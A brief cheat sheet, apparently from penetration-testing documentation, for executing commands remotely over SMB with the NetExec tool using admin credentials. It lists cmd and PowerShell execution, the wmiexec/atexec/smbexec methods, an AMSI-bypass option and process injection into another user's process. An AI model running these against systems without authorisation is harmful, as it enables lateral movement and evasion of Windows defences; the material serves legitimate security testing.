# SMB Protocol: Command Execution

Requires admin/Pwn3d! access.

```bash
# Execute cmd command (-x)
nxc smb <ip> -u Administrator -p 'Pass' -x whoami

# Execute PowerShell command (-X)
nxc smb <ip> -u Administrator -p 'Pass' -X '$PSVersionTable'

# Force specific execution method
nxc smb <ip> -u user -p pass -x whoami --exec-method wmiexec
nxc smb <ip> -u user -p pass -x whoami --exec-method atexec
nxc smb <ip> -u user -p pass -x whoami --exec-method smbexec

# Bypass AMSI for PowerShell
nxc smb <ip> -u user -p pass -X 'Get-Process' --amsi-bypass /path/to/payload

# Process Injection — run as another user's process (SYSTEM needed)
nxc smb <ip> -u user -p pass -M pi -o PID=<target_pid> EXEC=whoami
```

**Execution method order (automatic fallback):** wmiexec → atexec → smbexec
